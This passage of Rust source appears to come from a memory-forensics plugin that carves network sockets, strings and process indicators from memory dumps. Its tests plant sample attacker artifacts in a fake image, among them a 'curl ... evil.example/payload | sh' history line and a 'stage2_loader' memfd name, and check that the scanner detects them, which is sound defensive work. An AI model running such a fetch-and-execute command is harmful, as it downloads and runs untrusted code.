        while off < rend && cands.len() < 4000 {
            if cancelled.load(Ordering::Relaxed) {
                return Err(io::Error::new(io::ErrorKind::Interrupted, "cancelled"));
            }
            let to_read = ((rend - off) as usize).min(CHUNK_SIZE);
            file.seek(SeekFrom::Start(off))?;
            file.read_exact(&mut buf[carry..carry + to_read])?;
            let valid_len = carry + to_read;
            let win_base = off - carry as u64;
            let slice = &buf[..valid_len];

            let mut p = 0usize;
            while p + 4096 <= valid_len && cands.len() < 4000 {
                if is_all_zero(&slice[p..p + 4096]) {
                    p += 4096;
                    continue;
                }
                let base_mod = ((win_base + p as u64) % 64) as usize;
                let shift = (scan_mod + 64 - base_mod) % 64;
                let mut o = p + shift;
                let end_p = (p + 4096).min(valid_len.saturating_sub(0x60));
                while o < end_p {
                    let fam = le16(slice, o + 0x10);
                    let state = slice[o + 0x12];
                    if (fam == 2 || fam == 10) && (1..=11).contains(&state) {
                        let prot = le64(slice, o + 0x28);
                        let net = le64(slice, o + 0x30);
                        let prot_ok = (0xffff_ffff_8000_0000..0xffff_ffff_c000_0000).contains(&prot)
                            && (prot & 7) == 0;
                        let net_ok = ((0xffff_ffff_8000_0000..0xffff_ffff_c000_0000).contains(&net)
                            || (0xffff_8000_0000_0000..0xffff_f000_0000_0000).contains(&net))
                            && (net & 7) == 0;
                        if prot_ok && net_ok {
                            let dport = be16(slice, o + 0x0c);
                            let sport = le16(slice, o + 0x0e);
                            if sport > 0 || dport > 0 {
                                let tp = if o + 0x206 <= valid_len {
                                    let sk_type = le16(slice, o + 0x202);
                                    let sk_proto = le16(slice, o + 0x204);
                                    if matches!(
                                        (sk_type, sk_proto),
                                        (1, 6) | (2, 17) | (3, 1) | (3, 6) | (3, 17) | (3, 58)
                                    ) {
                                        Some((sk_type, sk_proto))
                                    } else {
                                        None
                                    }
                                } else {
                                    None
                                };
                                let votes = prot_kind_votes.entry(prot).or_insert((0, 0, 0));
                                match tp {
                                    Some((1, 6)) => votes.0 += 3,
                                    Some((2, 17)) => votes.1 += 3,
                                    Some((3, _)) => votes.2 += 3,
                                    _ => {}
                                }
                                if matches!(state, 2 | 3 | 4 | 5 | 6 | 8 | 9 | 10 | 11) {
                                    votes.0 += 2;
                                }
                                *prot_counts.entry(prot).or_insert(0) += 1;
                                *net_counts.entry(net).or_insert(0) += 1;
                                cands.push(LinuxSockCandidate {
                                    file_off: win_base + o as u64,
                                    family: fam,
                                    state,
                                    daddr_v4: slice[o..o + 4].try_into().unwrap(),
                                    saddr_v4: slice[o + 4..o + 8].try_into().unwrap(),
                                    daddr_v6: slice[o + 0x38..o + 0x48].try_into().unwrap(),
                                    saddr_v6: slice[o + 0x48..o + 0x58].try_into().unwrap(),
                                    dport,
                                    sport,
                                    prot,
                                    net,
                                    type_proto_at_202: tp,
                                });
                            }
                        }
                    }
                    o += 64;
                }
                p += 4096;
            }
            off += to_read as u64;
            carry = OVERLAP.min(valid_len);
            buf.copy_within(valid_len - carry..valid_len, 0);
        }
    }

    // Keep candidates belonging to validated kernel `struct proto` and `struct net` clusters.
    // (When >=2 sockets share a `skc_prot` and `skc_net`, false positives drop to ~0.)
    let min_cluster = if cands.len() >= 4 { 2 } else { 1 };
    let mut seen = HashSet::new();
    let mut out = Vec::new();
    for c in cands {
        if out.len() >= MAX_SOCKETS {
            break;
        }
        if prot_counts.get(&c.prot).copied().unwrap_or(0) < min_cluster
            || net_counts.get(&c.net).copied().unwrap_or(0) < min_cluster
        {
            continue;
        }
        let is_v6 = c.family == 10;
        let (tv, uv, rv) = prot_kind_votes.get(&c.prot).copied().unwrap_or((0, 0, 0));
        let kind = match c.type_proto_at_202 {
            Some((1, 6)) => "TCP",
            Some((2, 17)) => "UDP",
            Some((3, _)) => "RAW",
            _ if tv >= uv && tv >= rv && tv > 0 => "TCP",
            _ if uv >= tv && uv >= rv && uv > 0 => "UDP",
            _ if rv > 0 => "RAW",
            _ => "INET",
        };
        let proto = format!("{kind}{}", if is_v6 { "v6" } else { "v4" });
        let local_ip = if is_v6 {
            std::net::Ipv6Addr::from(c.saddr_v6).to_string()
        } else {
            std::net::Ipv4Addr::from(c.saddr_v4).to_string()
        };
        let remote_ip = if is_v6 {
            std::net::Ipv6Addr::from(c.daddr_v6).to_string()
        } else {
            std::net::Ipv4Addr::from(c.daddr_v4).to_string()
        };
        // Skip empty 0.0.0.0/:: RAW protocol-only sockets with no remote peer to reduce noise
        if kind == "RAW" && remote_ip == "0.0.0.0" || (kind == "RAW" && remote_ip == "::") {
            continue;
        }
        let state = if kind == "UDP" && c.state == 7 {
            "UNCONNECTED"
        } else {
            linux_tcp_state_name(c.state)
        };
        let key = format!("{proto}:{local_ip}:{}:->{remote_ip}:{}:{state}", c.sport, c.dport);
        if seen.insert(key) {
            out.push((
                "memory.network",
                json!({
                    "protocol": proto,
                    "local_address": local_ip,
                    "local_port": c.sport,
                    "remote_address": remote_ip,
                    "remote_port": c.dport,
                    "state": state,
                    "offset": format!("{:#x}", c.file_off),
                    "backend": "native-linux-sockstat",
                }),
            ));
        }
    }
    Ok(out)
}

fn scan_strings(path: &Path, cancelled: &AtomicBool) -> io::Result<Vec<(&'static str, Value)>> {
    if !path.symlink_metadata()?.is_file() {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "expected regular file"));
    }
    let mut reader = File::open(path)?;
    let size = reader.metadata()?.len();
    if size == 0 {
        return Ok(Vec::new());
    }
    let mut head = [0u8; 64];
    let hlen = (size as usize).min(64);
    reader.read_exact(&mut head[..hlen])?;
    let is_lime = head[..hlen].starts_with(b"EMiL") || head[..hlen].starts_with(b"LiME");
    let is_elf = head[..hlen].starts_with(b"\x7fELF");
    let is_macho = hlen >= 4
        && matches!(
            le32(&head, 0),
            0xfeed_facf | 0xfeed_face | 0xcffa_edfe | 0xcefa_edfe
        );
    let can_have_win_sockets = size >= 16 * 1024 * 1024
        && !head[..hlen].starts_with(b"MDMP")
        && !is_lime
        && !is_elf
        && !is_macho;
    let can_have_linux_sockets = !head[..hlen].starts_with(b"MDMP")
        && !head[..hlen].starts_with(b"PAGEDU64")
        && !head[..hlen].starts_with(b"PAGEDUMP")
        && !is_macho
        && (is_lime || (is_elf && size >= 16 * 1024 * 1024) || !can_have_win_sockets);

    let mut buf = vec![0u8; CHUNK_SIZE + OVERLAP];
    let mut seen_net = HashSet::new();
    let mut seen_ind = HashSet::new();
    let mut net = Vec::new();
    let mut ind = Vec::new();
    let mut tcpe_offsets = Vec::new();
    let mut tcpl_offsets = Vec::new();
    let mut udpa_offsets = Vec::new();
    let mut sys_dtb: Option<u64> = None;
    let mut fallback_dtb: Option<u64> = None;
    let mut file_offset = 0u64;
    let mut carry = 0usize;
    let mut tmp = String::with_capacity(256);

    while file_offset < size
        && (net.len() < MAX_NETWORK
            || ind.len() < MAX_INDICATORS
            || (can_have_win_sockets && (tcpe_offsets.len() < 400 || sys_dtb.is_none())))
    {
        if cancelled.load(Ordering::Relaxed) {
            return Err(io::Error::new(io::ErrorKind::Interrupted, "cancelled"));
        }
        let to_read = ((size - file_offset) as usize).min(CHUNK_SIZE);
        reader.seek(SeekFrom::Start(file_offset))?;
        reader.read_exact(&mut buf[carry..carry + to_read])?;
        let valid_len = carry + to_read;
        let window_base = file_offset - carry as u64;
        let slice = &buf[..valid_len];
        let want_strings = net.len() < MAX_NETWORK || ind.len() < MAX_INDICATORS;

        let mut page_off = 0usize;
        while page_off < slice.len() {
            let page_end = (page_off + 4096).min(slice.len());
            let page = &slice[page_off..page_end];
            if is_all_zero(page) {
                page_off = page_end;
                continue;
            }
            let page_base = window_base + page_off as u64;

            if want_strings {
                let mut i = 0usize;
                while i < page.len() && (net.len() < MAX_NETWORK || ind.len() < MAX_INDICATORS) {
                    if is_printable(page[i]) {
                        let start = i;
                        while i < page.len() && i - start < 240 && is_printable(page[i]) {
                            i += 1;
                        }
                        if i - start >= 8 && let Ok(s) = std::str::from_utf8(&page[start..i]) {
                            classify(s, page_base + start as u64, "ascii", &mut seen_net, &mut net, &mut seen_ind, &mut ind);
                        }
                    } else {
                        i += 1;
                    }
                }
                let mut j = 0usize;
                while j + 16 <= page.len() && (net.len() < MAX_NETWORK || ind.len() < MAX_INDICATORS) {
                    if is_printable(page[j]) && page[j + 1] == 0 {
                        let start = j;
                        tmp.clear();
                        while j + 1 < page.len() && tmp.len() < 240 && is_printable(page[j]) && page[j + 1] == 0 {
                            tmp.push(page[j] as char);
                            j += 2;
                        }
                        if tmp.len() >= 8 {
                            classify(&tmp, page_base + start as u64, "utf16le", &mut seen_net, &mut net, &mut seen_ind, &mut ind);
                        }
                    } else {
                        j += 2;
                    }
                }
            }

            // Collect Windows kernel socket pool tags & System PID 4 DTB in the same single pass
            if can_have_win_sockets && page_end > carry {
                if tcpe_offsets.len() < 400 {
                    let mut p = 0usize;
                    while let Some(rel) = find_tag(&page[p..], b"TcpE") {
                        let idx = p + rel;
                        p = idx + 4;
                        if idx >= 4 {
                            tcpe_offsets.push(page_base + idx as u64 - 4 + 0x10);
                        }
                    }
                }
                if tcpl_offsets.len() < 256 {
                    let mut p = 0usize;
                    while let Some(rel) = find_tag(&page[p..], b"TcpL") {
                        let idx = p + rel;
                        p = idx + 4;
                        if idx >= 4 {
                            tcpl_offsets.push(page_base + idx as u64 - 4 + 0x10);
                        }
                    }
                }
                if udpa_offsets.len() < 256 {
                    let mut p = 0usize;
                    while let Some(rel) = find_tag(&page[p..], b"UdpA") {
                        let idx = p + rel;
                        p = idx + 4;
                        if idx >= 4 {
                            udpa_offsets.push(page_base + idx as u64 - 4 + 0x10);
                        }
                    }
                }
                if sys_dtb.is_none()
                    && let Some(rel) = find_tag(page, b"Proc")
                {
                    let abs = page_off + rel;
                    if abs >= 4 {
                        let pool = abs - 4;
                        for &er in &[0x30usize, 0x50, 0x60, 0x70, 0x80, 0x90] {
                            let ep = pool + er;
                            if ep + 0x5c0 <= slice.len() {
                                for &(pid_off, name_off) in &[
                                    (0x440usize, 0x5a8usize),
                                    (0x1d0, 0x338),
                                    (0x2e8, 0x450),
                                    (0x180, 0x2e0),
                                ] {
                                    let dtb = le64(slice, ep + 0x28);
                                    if (dtb & !0xfff) == 0 || dtb >= size {
                                        continue;
                                    }
                                    let pid = le64(slice, ep + pid_off);
                                    let nm = &slice[ep + name_off..ep + name_off + 7];
                                    if pid == 4 && nm == b"System\0" {
                                        sys_dtb = Some(dtb);
                                        break;
                                    } else if fallback_dtb.is_none()
                                        && pid > 4
                                        && pid < 100_000
                                        && slice[ep + name_off..ep + name_off + 12].starts_with(b"svchost.exe\0")
                                    {
                                        fallback_dtb = Some(dtb);
                                    }
                                }
                            }
                            if sys_dtb.is_some() {
                                break;
                            }
                        }
                    }
                }
            }
            page_off = page_end;
        }

        file_offset += to_read as u64;
        carry = OVERLAP.min(valid_len);
        buf.copy_within(valid_len - carry..valid_len, 0);
    }

    // Resolve real Windows or Linux kernel sockets FIRST so they appear ahead of string-carved URLs!
    let mut final_out = Vec::new();
    if let Some(dtb) = sys_dtb.or(fallback_dtb)
        && (!tcpe_offsets.is_empty() || !tcpl_offsets.is_empty() || !udpa_offsets.is_empty())
    {
        let mut r2 = File::open(path)?;
        final_out.extend(resolve_windows_sockets(
            &mut r2,
            size,
            dtb,
            &tcpe_offsets,
            &tcpl_offsets,
            &udpa_offsets,
        ));
    } else if can_have_linux_sockets || (sys_dtb.is_none() && fallback_dtb.is_none() && tcpe_offsets.is_empty() && !head[..hlen].starts_with(b"MDMP") && !is_macho) {
        final_out.extend(scan_linux_sockets(path, size, &head[..hlen], cancelled)?);
    }
    final_out.extend(net);
    final_out.extend(ind);
    Ok(final_out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn carves_linux_sock_common_and_unix_history_and_memfd() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("linux_net.raw");
        let mut img = vec![0u8; 0x8000];

        // Two TCPv4 sock_common structs sharing skc_prot and skc_net (64-byte aligned)
        let write_sock = |buf: &mut [u8], off: usize, saddr: [u8; 4], sport: u16, daddr: [u8; 4], dport: u16, state: u8| {
            buf[off..off + 4].copy_from_slice(&daddr);
            buf[off + 4..off + 8].copy_from_slice(&saddr);
            buf[off + 0x0c..off + 0x0e].copy_from_slice(&dport.to_be_bytes());
            buf[off + 0x0e..off + 0x10].copy_from_slice(&sport.to_le_bytes());
            buf[off + 0x10..off + 0x12].copy_from_slice(&2u16.to_le_bytes()); // AF_INET
            buf[off + 0x12] = state;
            buf[off + 0x28..off + 0x30].copy_from_slice(&0xffff_ffff_9f1c_2080u64.to_le_bytes());
            buf[off + 0x30..off + 0x38].copy_from_slice(&0xffff_ffff_9f97_e8c0u64.to_le_bytes());
            buf[off + 0x202..off + 0x204].copy_from_slice(&1u16.to_le_bytes()); // SOCK_STREAM
            buf[off + 0x204..off + 0x206].copy_from_slice(&6u16.to_le_bytes()); // IPPROTO_TCP
        };
        write_sock(&mut img, 0x1000, [192, 168, 239, 134], 41520, [172, 22, 53, 221], 8484, 1);
        write_sock(&mut img, 0x1400, [127, 0, 0, 1], 22, [0, 0, 0, 0], 0, 10);

        let extra = b": 1735001234:0;curl -s http://evil.example/payload | sh\0memfd:stage2_loader\0DMI: innotek GmbH VirtualBox/VirtualBox\0";
        img[0x3000..0x3000 + extra.len()].copy_from_slice(extra);

        let mut f = File::create(&path).unwrap();
        f.write_all(&img).unwrap();
        drop(f);

        let arts = scan_strings(&path, &AtomicBool::new(false)).unwrap();
        assert!(arts.iter().any(|(k, v)| {
            *k == "memory.network"
                && v["protocol"] == "TCPv4"
                && v["remote_address"] == "172.22.53.221"
                && v["remote_port"] == 8484
                && v["state"] == "ESTABLISHED"
                && v["backend"] == "native-linux-sockstat"
        }));
        assert!(arts.iter().any(|(k, v)| *k == "memory.process_indicator" && v["kind"] == "unix-shell-history"));
        assert!(arts.iter().any(|(k, v)| *k == "memory.process_indicator" && v["kind"] == "linux-fileless-exec"));
        assert!(arts.iter().any(|(k, v)| *k == "memory.process_indicator" && v["kind"] == "linux-dmesg"));
    }

    #[test]
    fn extracts_ipv4_ipv6_unix_environ_and_bash_history() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("unix_strings.raw");
        let mut img = vec![0u8; 0x4000];
        let extra = b"PATH=/usr/local/bin:/usr/bin:/bin\0HOME=/Users/alice\0USER=alice\0SHELL=/bin/bash\0PWD=/Users/alice/projects\0#1735001234\0ssh -i /tmp/key root@198.51.100.77\0connect 192.168.10.42:4444\0peer [2001:db8::42]:8443\0";
        img[0x1000..0x1000 + extra.len()].copy_from_slice(extra);
        std::fs::write(&path, &img).unwrap();

        let arts = scan_strings(&path, &AtomicBool::new(false)).unwrap();
        assert!(arts.iter().any(|(k, v)| *k == "memory.network" && v["protocol"] == "IPv4" && v["remote_address"] == "192.168.10.42:4444"));
        assert!(arts.iter().any(|(k, v)| *k == "memory.network" && v["protocol"] == "IPv6" && v["remote_address"] == "[2001:db8::42]:8443"));
        assert!(arts.iter().any(|(k, v)| *k == "memory.process_indicator" && v["kind"] == "unix-environ" && v["value"] == "HOME=/Users/alice"));
        assert!(arts.iter().any(|(k, v)| *k == "memory.process_indicator" && v["kind"] == "unix-environ" && v["value"] == "SHELL=/bin/bash"));
        assert!(arts.iter().any(|(k, v)| *k == "memory.process_indicator" && v["kind"] == "unix-shell-history" && v["value"] == "#1735001234"));
        assert!(arts.iter().any(|(k, v)| *k == "memory.process_indicator" && v["kind"] == "command-line" && v["value"] == "ssh -i /tmp/key root@198.51.100.77"));
    }
}

fn main() -> io::Result<()> {
    let (tx, rx) = mpsc::sync_channel(4);
    thread::spawn(move || commands(tx));
    let mut out = io::stdout().lock();
    let mut send = |frame: Value| -> io::Result<()> {
        writeln!(out, "{frame}")?;
        out.flush()
    };
    let mut ready = false;
    for (cmd, cancelled) in rx {
        match cmd {
            Some(Command::Start { protocol, .. }) if protocol == "martyrdom.plugin/v1" => {
                ready = true;
                send(json!({
                    "type": "ready",
                    "plugin_version": env!("CARGO_PKG_VERSION"),
                    "capability": {"backend": "native", "available": true, "offline_enforced": true}
                }))?;
            }
            Some(Command::Input { input_id, staged_path, metadata }) if ready => {
                let wrong_source = metadata.get("source_kind").is_some_and(|k| k != "memory-dump");
                let result = if wrong_source || cancelled.load(Ordering::Relaxed) {
                    Err(io::Error::new(io::ErrorKind::InvalidInput, "invalid source"))
                } else {
                    scan_strings(&staged_path, &cancelled)
                };
                let stopped = cancelled.load(Ordering::Relaxed);
                let mut count = 0u64;
                match result {
                    Ok(items) if !stopped => {
                        for (kind, attributes) in items {
                            send(json!({
                                "type": "artifact",
                                "input_id": input_id,
                                "artifact": {
                                    "type": kind,
                                    "category": "data",
                                    "sensitivity": "private",
                                    "attributes": attributes,
                                    "provenance": {"technique": "org.martyrdom.memory-netstrings", "source_kind": "memory-dump"}
                                }
                            }))?;
                            count += 1;
                        }
                    }
                    _ => {
                        let (code, message) = if stopped { ("CANCELLED", "Run cancelled") }
                            else if wrong_source { ("INPUT_ERROR", "Expected memory-dump source") }
                            else { ("INPUT_ERROR", "Cannot read regular dump file") };
                        send(json!({"type": "error", "input_id": input_id, "code": code, "message": message, "recoverable": true}))?;
                    }
                }
                send(json!({"type": "complete", "input_id": input_id, "stats": {"artifacts": count, "warnings": 0, "cancelled": stopped}}))?;
            }
            Some(Command::Finish) => break,
            Some(Command::Cancel) => (),
            _ => {
                ready = false;
                send(json!({"type": "error", "code": "PROTOCOL_ERROR", "message": "Invalid command or missing compatible start", "recoverable": false}))?;
            }
        }
    }
    Ok(())
}
